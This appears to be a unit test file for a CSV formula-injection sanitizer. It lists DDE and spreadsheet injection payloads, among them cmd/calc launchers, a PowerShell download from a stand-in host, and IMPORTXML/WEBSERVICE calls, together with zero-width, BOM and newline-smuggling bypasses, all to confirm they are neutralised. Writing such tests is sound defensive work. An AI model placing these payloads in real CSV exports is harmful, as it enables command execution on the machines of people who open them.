import unittest

from pycsvshield import analyze_cell, inspect_csv, sanitize_cell


DDE_PAYLOADS = [
    "=cmd|' /C calc'!A0",
    "=cmd|' /C notepad'!A0",
    "=cmd|'/C powershell -c \"iwr http://example.test\"'!A0",
    "=2+5+cmd|' /C calc'!A0",
    "|cmd",
    "|' /C calc'!A0",
    "=DDE(\"cmd\";\"\";\"calc\")",
    "=DDE(\"cmd\",\"\",\"calc\")",
    "=HYPERLINK(\"http://example.test\",\"click\")",
    "=IMPORTXML(\"http://example.test\",\"//a\")",
    "=IMPORTRANGE(\"http://example.test\",\"A1\")",
    "=IMPORTDATA(\"http://example.test\")",
    "=WEBSERVICE(\"http://example.test\")",
    "=FILTERXML(\"http://example.test\",\"//a\")",
    "+cmd|' /C calc'!A0",
    "-cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
]

HIDDEN_PREFIXES = [
    " ",
    "   ",
    "\t",
    "\r",
    "\n",
    "\r\n",
    "\v",
    "\f",
    "\x00",
    "\x01",
    "\x1f",
    "\x7f",
    "\u0085",
    "\u00a0",
    "\u2003",
    "\u2028",
    "\ufeff",
    "\u200b",
    "\u200c",
    "\u200d",
    "\u200e",
    "\u200f",
    "\u202a",
    "\u202b",
    "\u202c",
    "\u202d",
    "\u202e",
    "\u2060",
    "\u2061",
    "\u2062",
    "\u2063",
    "\u2064",
    "\u2066",
    "\u2067",
    "\u2068",
    "\u2069",
    "\u180e",
    "\u00ad",
    "\u061c",
]


class DdePayloadTests(unittest.TestCase):
    def test_all_dde_payloads_are_neutralized(self):
        for payload in DDE_PAYLOADS:
            with self.subTest(payload=payload):
                output = sanitize_cell(payload)
                self.assertTrue(output.startswith("'"))
                self.assertEqual(output[1:], payload)
                self.assertTrue(analyze_cell(payload).dangerous)

    def test_excel_calc_payload_trigger(self):
        self.assertEqual(analyze_cell("=cmd|' /C calc'!A0").trigger, "=")

    def test_excel_powershell_payload(self):
        payload = "=cmd|'/C powershell -c \"iwr http://example.test\"'!A0"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_google_sheets_importxml(self):
        payload = '=IMPORTXML("http://example.test","//a")'
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_google_sheets_importrange(self):
        payload = '=IMPORTRANGE("http://example.test","A1")'
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_libreoffice_dde(self):
        payload = '=DDE("cmd";"";"calc")'
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_pipe_command_at_start(self):
        self.assertEqual(sanitize_cell("|cmd"), "'|cmd")

    def test_pipe_command_after_space(self):
        self.assertEqual(sanitize_cell(" |cmd"), "' |cmd")

    def test_at_sum_payload(self):
        self.assertEqual(sanitize_cell("@SUM(A1:A9)"), "'@SUM(A1:A9)")

    def test_plus_command_payload(self):
        self.assertEqual(sanitize_cell("+cmd|' /C calc'!A0"), "'+cmd|' /C calc'!A0")

    def test_formula_with_quoted_argument(self):
        payload = '=IF(A1="x","y","z")'
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_formula_with_semicolons(self):
        payload = "=1;2;3"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_chained_equals_payload(self):
        self.assertEqual(sanitize_cell("==1+1"), "'==1+1")

    def test_uppercase_dde_payload(self):
        payload = "=CMD|' /C CALC'!A0"
        self.assertEqual(sanitize_cell(payload), "'" + payload)


class HiddenPrefixBypassTests(unittest.TestCase):
    def test_every_hidden_prefix_hides_an_equals_payload(self):
        for prefix in HIDDEN_PREFIXES:
            with self.subTest(prefix=repr(prefix)):
                payload = prefix + "=cmd|' /C calc'!A0"
                self.assertTrue(analyze_cell(payload).dangerous)
                self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_bom_then_space_then_equals(self):
        payload = "\ufeff =1+1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_two_boms_then_equals(self):
        payload = "\ufeff\ufeff=1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_zero_width_between_equals_and_command(self):
        payload = "=\u200bcmd|' /C calc'!A0"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_null_between_prefix_and_trigger(self):
        payload = "\x00\x00=1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_raw_quoted_formula(self):
        self.assertEqual(sanitize_cell('"=1+1"'), '\'"=1+1"')

    def test_double_quoted_formula(self):
        self.assertEqual(sanitize_cell('""=1+1'), '\'""=1+1')

    def test_only_hidden_characters_is_safe(self):
        for prefix in ("\ufeff", "\u200b", "\x00", "\u00ad"):
            with self.subTest(prefix=repr(prefix)):
                self.assertEqual(sanitize_cell(prefix), prefix)

    def test_only_newline_is_safe(self):
        self.assertEqual(sanitize_cell("\n"), "\n")

    def test_only_whitespace_is_safe(self):
        self.assertEqual(sanitize_cell("   "), "   ")


class EmbeddedLineTests(unittest.TestCase):
    def test_embedded_lf_formula(self):
        payload = "ok\n=1+1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_embedded_cr_formula(self):
        payload = "ok\r=1+1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_embedded_crlf_formula(self):
        payload = "ok\r\n=1+1"
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_embedded_newline_hidden_prefix(self):
        payload = "ok\n\u200b=1+1"
        self.assertTrue(analyze_cell(payload).dangerous)

    def test_embedded_newline_pipe(self):
        payload = "ok\n|cmd"
        self.assertTrue(analyze_cell(payload).dangerous)

    def test_embedded_newline_tab_equals(self):
        payload = "ok\n\t=cmd"
        self.assertTrue(analyze_cell(payload).dangerous)

    def test_three_lines_second_dangerous(self):
        payload = "one\ntwo\n=cmd"
        self.assertTrue(analyze_cell(payload).dangerous)

    def test_three_lines_third_dangerous(self):
        payload = "one\ntwo\nthree\n@SUM(A1)"
        self.assertTrue(analyze_cell(payload).dangerous)

    def test_embedded_vertical_tab_formula(self):
        payload = "ok\v=1+1"
        self.assertTrue(analyze_cell(payload).dangerous)
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_embedded_unicode_line_separator_formula(self):
        payload = "ok\u2028=1+1"
        self.assertTrue(analyze_cell(payload).dangerous)
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_multiline_benign_text_unchanged(self):
        payload = "line one\nline two\r\nline three"
        self.assertEqual(sanitize_cell(payload), payload)

    def test_multiline_equals_in_middle_of_line_safe(self):
        payload = "line one\na=b"
        self.assertEqual(sanitize_cell(payload), payload)

    def test_smuggled_negative_expression(self):
        payload = "ok\n-1+1"
        self.assertEqual(analyze_cell(payload).kind, "smuggling")

    def test_smuggled_negative_number_is_prefixed_conservatively(self):
        payload = "ok\n-42"
        self.assertTrue(analyze_cell(payload).dangerous)
        self.assertEqual(sanitize_cell(payload), "'" + payload)

    def test_smuggled_payload_after_quoted_csv_cell(self):
        report = inspect_csv('name,value\nx,"ok\n=1+1"\n')
        self.assertFalse(report.clean)
        self.assertEqual(len(report.findings), 1)
        self.assertEqual(report.findings[0].row, 2)
        self.assertEqual(report.findings[0].column, 2)
        self.assertEqual(report.findings[0].kind, "newline_smuggling")

    def test_quoted_multiline_benign_is_clean(self):
        report = inspect_csv('name,value\nx,"ok\nfine"\n')
        self.assertTrue(report.clean)


if __name__ == "__main__":
    unittest.main()
